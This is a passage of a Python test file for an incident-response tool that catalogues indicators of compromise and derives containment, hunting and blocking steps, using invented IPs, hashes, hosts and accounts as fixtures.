    assert digests("5a" * 32, family, "analysis/a/2.csv") == {"md5": "6b" * 16}
    assert digests(PARENT_SHA256, family, "analysis/a/3.csv") is None
    # A text line: the label stands alone, and an unlabelled run joins nothing.
    line = f"file x.bin sha256={'7c' * 32} md5: {'8d' * 16} parentmd5={PARENT_MD5} {'9e' * 20}"
    assert I._sibling_digests("7c" * 32, [line], []) == {"md5": "8d" * 16}
    # Two records that disagree on an algorithm give none of it.
    rows = [{"SHA256": "7c" * 32, "MD5": "8d" * 16}, {"SHA256": "7c" * 32, "MD5": "9e" * 16, "SHA1": SHA1}]
    assert I._sibling_digests("7c" * 32, rows, []) == {"sha1": SHA1}


def test_typed_sibling_digests_are_one_entity_and_each_is_written_once(tmp_path):
    seen = _sight(1, digests={"md5": MD5})
    d = _case(tmp_path, [{"indicators": [_row(SHA256, kind="hash", sightings=(seen,))]},
                         {"indicators": [_row(MD5, kind="hash", side="undetermined", sightings=(2,))]}])
    cat = build_catalog(d)
    hashes = [r for r in _all(cat) if r["category"] == "hash"]
    assert [r["value"] for r in hashes] == [SHA256] and hashes[0]["digests"] == [MD5]
    assert hashes[0]["side"] == "attacker" and hashes[0]["claim_ids"] == ["C0001", "C0002"]
    assert [r["value"] for r in _csv(cat)] == [SHA256, MD5]
    # Sightings that disagree on an algorithm name no sibling.
    d = _case(tmp_path / "two", [{"indicators": [_row(SHA256, kind="hash", sightings=(
        _sight(1, digests={"md5": MD5}), _sight(2, digests={"md5": PARENT_MD5})))]}])
    assert _one(build_catalog(d), SHA256)["digests"] == []


# ── an account on an outside realm ───────────────────────────────────────

def test_at_is_kept_for_an_account_only_and_changes_the_use():
    row, _why = I.normalize_row({"type": "account", "value": "svc-sync", "side": "attacker",
                                 "at": " files.example.net "})
    assert row["at"] == "files.example.net"
    assert "at" not in I.normalize_row({"type": "ip", "value": "203.0.113.9", "side": "attacker", "at": "x"})[0]
    assert "at" not in I.normalize_row({"type": "account", "value": "svc-sync", "side": "attacker",
                                        "at": "x" * 121})[0]
    assert I.use_for("incident", "attacker", "account", "svc-sync", realm="files.example.net") == ["hunt"]
    assert I.use_for("incident", "attacker", "account", "svc-sync") == ["contain", "hunt"]
    assert I.use_for("incident", "third_party", "account", "svc-sync", realm="files.example.net") == ["request"]


def _realm_case(tmp_path, monkeypatch, line):
    case, l = _case_log(tmp_path, monkeypatch)
    _links(case, "CORP-WS01")
    (case / "CASE.md").write_text(INCIDENT, encoding="utf-8")
    _table(case, "analysis/corp-ws01/config.csv")
    cid = _call(l, "<py>:table_table_grep", json.dumps({"path": "analysis/corp-ws01/config.csv", "hits": [line]}),
                args={"pattern": "login", "path": "analysis/corp-ws01/config.csv"})
    return case, cid


def _store(case, cid, kept):
    (case / ".atlas" / "claim_graph.json").write_text(json.dumps({"nodes": {"C0001": {
        "id": "C0001", "kind": "claim", "status": "new", "confidence": "LIKELY", "host": "CORP-WS01",
        "statement": "The sync tool logged in with svc-sync.", "input_call_ids": [cid],
        "indicators": kept}}, "edges": []}))


def test_a_realm_the_cited_row_shows_beside_the_account_makes_it_a_hunt_item(tmp_path, monkeypatch):
    from core.recommendations import objects_for
    case, cid = _realm_case(tmp_path, monkeypatch, {
        "Computer": "CORP-WS01", "TimeCreated": "2031-03-04 10:16:00", "server": "files.example.net",
        "login": "svc-sync"})
    kept = I.validate([{"type": "account", "value": "svc-sync", "side": "attacker", "at": "files.example.net"}],
                      call_ids=[cid], case_dir=str(case), frame="incident", host="CORP-WS01")["kept"]
    assert kept[0]["at"] == "files.example.net" and "at_note" not in kept[0]
    _store(case, cid, kept)
    cat = build_catalog(case)
    row = _one(cat, "svc-sync")
    assert row["use"] == ["hunt"] and row["at"] == "files.example.net"
    assert "attacker account at files.example.net" in render_markdown(cat, case_id="CASE-A")
    assert "## Contain" not in render_markdown(cat, case_id="CASE-A")
    claim = json.loads((case / ".atlas" / "claim_graph.json").read_text())["nodes"]["C0001"]
    ents = typed_entities(case)
    assert objects_for("credentials", claim, frame="incident", entities=ents) == []
    assert objects_for("credentials", claim, frame="incident") == []        # the row itself, with no entity at hand
    del claim["indicators"][0]["at"]
    assert objects_for("credentials", claim, frame="incident") == ["svc-sync"]


def test_a_realm_no_cited_row_shows_or_an_own_system_is_dropped_and_contain_stays(tmp_path, monkeypatch):
    case, cid = _realm_case(tmp_path, monkeypatch, {
        "Computer": "CORP-WS01", "TimeCreated": "2031-03-04 10:16:00", "server": "files.example.net",
        "login": "svc-sync"})
    for at, why in (("vault.example.net", "no cited row that shows the account shows it"),
                    ("CORP-WS01", "one of the case's own systems")):
        kept = I.validate([{"type": "account", "value": "svc-sync", "side": "attacker", "at": at}],
                          call_ids=[cid], case_dir=str(case), frame="incident", host="CORP-WS01")["kept"]
        assert "at" not in kept[0] and why in kept[0]["at_note"], at
        _store(case, cid, kept)
        assert _one(build_catalog(case), "svc-sync")["use"] == ["contain", "hunt"]


def test_a_realm_that_became_an_own_system_after_the_record_no_longer_stands(tmp_path, monkeypatch):
    from core.recommendations import objects_for
    case, cid = _realm_case(tmp_path, monkeypatch, {
        "Computer": "CORP-WS01", "TimeCreated": "2031-03-04 10:16:00", "server": "CORP-WS02",
        "login": "svc-sync"})
    kept = I.validate([{"type": "account", "value": "svc-sync", "side": "attacker", "at": "CORP-WS02"}],
                      call_ids=[cid], case_dir=str(case), frame="incident", host="CORP-WS01")["kept"]
    assert kept[0]["at"] == "CORP-WS02"                     # no own system when the row was typed
    _store(case, cid, kept)
    assert _one(build_catalog(case), "svc-sync")["use"] == ["hunt"]
    _links(case, "CORP-WS01", "CORP-WS02", kind="disk")     # the binding arrives later
    row = _one(build_catalog(case), "svc-sync")
    assert row["at"] == "" and row["use"] == ["contain", "hunt"]
    claim = json.loads((case / ".atlas" / "claim_graph.json").read_text())["nodes"]["C0001"]
    assert objects_for("credentials", claim, frame="incident", entities=typed_entities(case)) == ["svc-sync"]


def test_one_finding_without_the_realm_keeps_the_account_contained(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("svc-sync", kind="account", at="files.example.net")]},
                         {"indicators": [_row("svc-sync", kind="account", sightings=(2,))]}])
    row = _one(build_catalog(d), "svc-sync")
    assert row["at"] == "" and row["use"] == ["contain", "hunt"]


# ── the plan reads the same entity ───────────────────────────────────────

def test_a_disputed_value_is_on_no_step(tmp_path):
    from core.recommendations import _row_reading, objects_for
    d = _case(tmp_path, [{"indicators": [_row("203.0.113.9", side="attacker"),
                                         _row("jane.doe", kind="account", side="attacker")]},
                         {"indicators": [_row("203.0.113.9", side="victim", sightings=(2,)),
                                         _row("jane.doe", kind="account", side="third_party", sightings=(2,))]}])
    ents = typed_entities(d)
    claim = json.loads((d / ".atlas" / "claim_graph.json").read_text())["nodes"]["C0001"]
    assert objects_for("block", claim, frame="incident", entities=ents) == []
    assert objects_for("credentials", claim, frame="incident", entities=ents) == []
    assert _row_reading(claim["indicators"][0], "incident", None, ents)[:2] == ("undetermined", ["review"])
    # The catalogue's block rows, which the plan's block step reads, hold it neither.
    assert not [r for r in build_catalog(d)["iocs"] if "block" in r["use"]]
    from core.claim_graph import load_graph
    from core.recommendations import _plan_inputs, _wanted_acts

    def block_operands(case):
        want = _wanted_acts(case, load_graph(case), "en", _plan_inputs(str(case), f"entity-test:{case}"))
        return sorted((want.get("block") or {"operands": {}})["operands"])
    assert block_operands(d) == []
    agreed = _case(tmp_path / "agreed", [{"indicators": [_row("203.0.113.9", side="attacker")]},
                                         {"indicators": [_row("203.0.113.9", side="attacker", sightings=(2,))]}])
    assert block_operands(agreed) == ["203.0.113.9"]


def test_no_fixture_value_of_this_module_is_in_the_code():
    """The entity step knows shapes, never values: none of this module's
    invented names stands in the modules under test."""
    root = Path(__file__).resolve().parents[2]
    code = "".join((root / p).read_text(encoding="utf-8").lower()
                   for p in ("core/ioc_catalog.py", "core/indicators.py"))
    for token in ("svc-sync", "files.example.net", "corp-ws02", PAYLOAD.lower(), MD5, SHA256):
        assert token not in code, token


# ── what another finding's prose repeats ─────────────────────────────────

def test_another_url_on_a_typed_urls_host_is_a_value_of_its_own(tmp_path):
    a, b = "https://files.example.net/a.exe", "https://files.example.net/b.exe"
    said = {"statement": f"The loader then fetched {b} and ran it.", "host": "CORP-WS02"}
    cat = build_catalog(_case(tmp_path, [{"indicators": [_row(a, kind="url")]}, said], named={}))
    assert _one(cat, a)["claim_ids"] == ["C0001"] and _one(cat, b)["claim_ids"] == ["C0002"]
    # A prose URL on a typed domain keeps its row too.
    cat = build_catalog(_case(tmp_path / "d", [{"indicators": [_row("files.example.net", kind="domain")]}, said],
                              named={}))
    assert _one(cat, "files.example.net")["claim_ids"] == ["C0001"] and _one(cat, b)["claim_ids"] == ["C0002"]


def test_a_typed_paths_file_name_in_another_finding_repeats_no_typed_row(tmp_path):
    """A typed path is often a system binary's name in the wrong folder: the
    name in another finding is that finding's own file."""
    path = r"C:\Users\Public\svchost.exe"
    cat = build_catalog(_case(tmp_path, [
        {"indicators": [_row(path, kind="path")]},
        {"statement": r"The service host svchost.exe started cmd.exe under C:\Windows\System32 at boot.",
         "host": "CORP-WS02"}], named={}))
    row = _one(cat, path)
    assert row["claim_ids"] == ["C0001"] and row["count"] == 1
    # Beside the row in its own finding the file name is the typed path.
    own = build_catalog(_case(tmp_path / "o", [
        {"statement": f"The attacker dropped {path}; svchost.exe then beaconed.",
         "indicators": [_row(path, kind="path")]}], named={}))
    assert [r["value"] for r in _all(own) if "svchost" in r["value"].lower()] == [path]


def test_a_shared_services_host_is_no_form_of_a_typed_url_on_it(tmp_path, monkeypatch):
    from core import shared_infrastructure as S
    lists = tmp_path / "shared_infrastructure.json"
    lists.write_text(json.dumps({"built": "2031-02-01T00:00:00Z", "edges": [],
                                 "vendors": {"Example drive": ["drive.example-vendor.com"]}, "popular": {}}))
    monkeypatch.setattr(S, "PATH", lists)
    S._load.cache_clear()
    try:
        url = "https://drive.example-vendor.com/f/abc123"
        cat = build_catalog(_case(tmp_path, [
            {"indicators": [_row(url, kind="url")]},
            {"statement": "The user synced documents with drive.example-vendor.com every day.",
             "host": "CORP-WS02"}], named={}))
        assert _one(cat, url)["claim_ids"] == ["C0001"]
    finally:
        S._load.cache_clear()


def test_an_own_accounts_bare_name_joins_it_when_the_own_side_settles_the_sides(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("EXAMPLE\\svc-sync", kind="account", side="victim")]},
                         {"indicators": [_row("svc-sync", kind="account", side="third_party", sightings=(2,))]}])
    ents = typed_entities(d, assets={"values": {"account:svc-sync": {"value": "svc-sync", "kind": "account"}},
                                     "hosts": []})
    assert ents.of("account", "svc-sync") is ents.of("account", "example\\svc-sync")
    assert ents.of("account", "svc-sync").side == "victim"


def test_neutral_frame_a_private_address_note_names_the_perimeter_not_an_owner(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.7", side="attacker")]},
                         {"indicators": [_row("10.0.0.7", side="victim", sightings=(2,))]}], brief=NEUTRAL)
    e = typed_entities(d).of("ip", "10.0.0.7")
    assert e.side == "victim" and e.compromised and "inside the perimeter (a private address)" in e.note
    assert "owner" not in e.note


# ── what an own asset did in a finding ───────────────────────────────────

ENVIRONMENT = (INCIDENT + "\n## Environment\n\n| Kind | Value | Notes |\n|------|-------|-------|\n"
               "| range | 10.0.0.0/24 | |\n| domain | corp.example.com | |\n")
_STAGE = "http://files.corp.example.com/drop/stage.zip"


def _acting(tmp_path, own=None, outside=None, brief=ENVIRONMENT, more=()):
    own = {"side": "victim", "role": "source", **(own or {})}
    rows = [_row("10.0.0.23", **own), _row("203.0.113.9", **(outside or {}))]
    return _case(tmp_path, [{"indicators": rows}, *more], brief=brief)


def test_an_own_asset_stated_as_the_source_of_attacker_activity_is_marked_used(tmp_path):
    d = _case(tmp_path, [{"indicators": [
        _row("10.0.0.23", side="victim", role="source"),
        _row(_STAGE, kind="url", side="undetermined", role="source"), _row("203.0.113.9")]}], brief=ENVIRONMENT)
    cat = build_catalog(d)
    src = _one(cat, "10.0.0.23")
    assert src in cat["affected_assets"] and src["side"] == "victim" and src["compromised"] is True
    assert src["use"] == ["scope", "hunt"] and "used by the attacker" in src["why"]
    assert "stated as the source of activity" in src["note"]
    assert "network range 10.0.0.0/24 (the case brief's Environment table)" in src["note"]
    url = _one(cat, _STAGE)
    assert url in cat["affected_assets"] and url["side"] == "victim" and url["compromised"] is True
    assert "block" not in url["use"] and "a name under corp.example.com" in url["note"]
    assert _one(cat, "203.0.113.9")["side"] == "attacker" and _one(cat, "203.0.113.9")["use"] == ["block"]
    # the mark is the entity step's: the stored rows keep what the finding stated
    stored = json.loads((d / ".atlas" / "claim_graph.json").read_text())["nodes"]["C0001"]["indicators"]
    assert [(r["side"], r.get("compromised"), r.get("note")) for r in stored[:2]] == [
        ("victim", None, None), ("undetermined", None, None)]


def test_the_moment_the_attacker_first_acted_names_the_attackers_too(tmp_path):
    d = _case(tmp_path, [{"indicators": [
        _row("10.0.0.23", side="undetermined", role="source"),
        _row("svc-backup", kind="account", side="victim", attacker_from="2031-03-01 08:12:00")]}], brief=ENVIRONMENT)
    e = typed_entities(d).of("ip", "10.0.0.23")
    assert e.side == "victim" and e.compromised


@pytest.mark.parametrize("own, outside, why", [
    ({"role": "target"}, {}, "the activity only reached it"),
    ({"role": ""}, {}, "no role stated"),
    ({}, {"side": "third_party"}, "the finding names nothing of the attacker's"),
    ({"sightings": [_sight(1, cited=False)]}, {}, "no cited call shows the value"),
    ({"side": "third_party"}, {}, "the finding gives the value to a third party"),
])
def test_an_own_asset_is_not_marked_without_all_of_it(tmp_path, own, outside, why):
    e = typed_entities(_acting(tmp_path, own, outside)).of("ip", "10.0.0.23")
    assert not e.compromised and "source of activity" not in e.note, why
    assert e.side == own.get("side", "victim") and "hunt" not in e.use


def test_the_attackers_row_of_another_finding_marks_nothing(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.23", side="victim", role="source")]},
                         {"indicators": [_row("203.0.113.9", sightings=(2,))]}], brief=ENVIRONMENT)
    assert not typed_entities(d).of("ip", "10.0.0.23").compromised


@pytest.mark.parametrize("brief", [NEUTRAL, SUBJECT])
def test_only_a_victims_case_marks_by_the_role(tmp_path, brief):
    env = ENVIRONMENT.replace(INCIDENT, brief)
    e = typed_entities(_acting(tmp_path, brief=env)).of("ip", "10.0.0.23")
    assert not e.compromised and "source of activity" not in e.note


@pytest.mark.parametrize("side, marked", [("victim", True), ("undetermined", False), ("third_party", False)])
def test_a_source_no_own_asset_entry_names_is_the_owners_only_where_its_finding_says_so(tmp_path, side, marked):
    # no Environment table: whose 10.0.0.23 is, is the finding's own statement
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.23", side=side, role="source"), _row("203.0.113.9")]}])
    e = typed_entities(d).of("ip", "10.0.0.23")
    assert e.side == side and bool(e.compromised) is marked
    if marked:
        assert e.use == ["scope", "hunt"] and e.note.endswith("and as the owner's")
        cat = build_catalog(d)
        assert _one(cat, "10.0.0.23") in cat["affected_assets"]
    else:
        assert not e.note


def test_one_finding_that_states_the_source_marks_the_entity_of_two(tmp_path):
    d = _acting(tmp_path, more=[{"indicators": [_row("10.0.0.23", side="victim", role="target", sightings=(2,))]}])
    e = typed_entities(d).of("ip", "10.0.0.23")
    assert e.side == "victim" and e.compromised and e.claim_ids == ["C0001", "C0002"]
    assert "(C0001)" in e.note


def test_a_value_every_machine_holds_is_never_marked_as_a_source(tmp_path):
    d = _case(tmp_path, [{"indicators": [
        _row("C:\\ProgramData\\stage\\svc-sync.exe", kind="path"),
        _row("NT AUTHORITY\\SYSTEM", kind="account", side="victim", role="source"),
        _row("LocalSystem", kind="account", side="victim", role="source"),
        _row("127.0.0.1", side="victim", role="source"),
        _row("0.0.0.0", side="victim", role="source"),
        _row("CORP\\jane.doe", kind="account", side="victim", role="source")]}], brief=ENVIRONMENT)
    ents = typed_entities(d)
    for kind, value in (("account", "nt authority\\system"), ("account", "localsystem"),
                        ("ip", "127.0.0.1"), ("ip", "0.0.0.0")):
        e = ents.of(kind, value)
        assert e.side == "victim" and not e.compromised and e.use == ["scope"], value
        assert "source of activity" not in e.note, value
    issued = ents.of("account", "corp\\jane.doe")
    assert issued.compromised and issued.use == ["scope", "contain", "hunt"]


@pytest.mark.parametrize("own", [
    {"side": "attacker", "role": "source"},     # sided by the entity step
    {"side": "victim", "compromised": True},    # as the record-time check stored it
])
def test_a_stated_attacker_on_an_own_asset_names_the_attackers_for_its_finding(tmp_path, own):
    d = _case(tmp_path, [{"indicators": [
        _row("10.0.0.23", **own),
        _row("CORP\\jane.doe", kind="account", side="victim", role="source")]}], brief=ENVIRONMENT)
    ents = typed_entities(d)
    assert ents.of("ip", "10.0.0.23").side == "victim" and ents.of("ip", "10.0.0.23").compromised
    account = ents.of("account", "corp\\jane.doe")
    assert account.side == "victim" and account.compromised
    assert "a finding that names the attacker's" in account.note


@pytest.mark.parametrize("techniques, marked", [(["T1021.002"], True), ([], False), (None, False)])
def test_a_finding_between_own_systems_marks_its_sources_by_its_technique(tmp_path, techniques, marked):
    node = {"indicators": [_row("10.0.0.23", side="victim", role="source"),
                           _row("CORP\\jane.doe", kind="account", side="victim", role="source"),
                           _row("CORP-FS01", kind="host", side="victim", role="target")]}
    if techniques is not None:
        node["validated_techniques"] = techniques
    ents = typed_entities(_case(tmp_path, [node], brief=ENVIRONMENT))
    src, account, reached = ents.of("ip", "10.0.0.23"), ents.of("account", "corp\\jane.doe"), ents.of("host", "corp-fs01")
    assert bool(src.compromised) is marked and bool(account.compromised) is marked
    assert reached.side == "victim" and not reached.compromised and reached.use == ["scope"]
    if marked:
        assert src.use == ["scope", "hunt"] and account.use == ["scope", "contain", "hunt"]
        assert "a finding that states an attack technique, matches own asset" in src.note
    else:
        assert src.use == ["scope"] and account.use == ["scope"] and "source of activity" not in src.note


def test_the_technique_of_another_finding_marks_nothing(tmp_path):
    d = _case(tmp_path, [{"indicators": [_row("10.0.0.23", side="victim", role="source")]},
                         {"validated_techniques": ["T1021.002"],
                          "indicators": [_row("CORP-FS01", kind="host", side="victim", role="target", sightings=(2,))]}],
              brief=ENVIRONMENT)
    assert not typed_entities(d).of("ip", "10.0.0.23").compromised
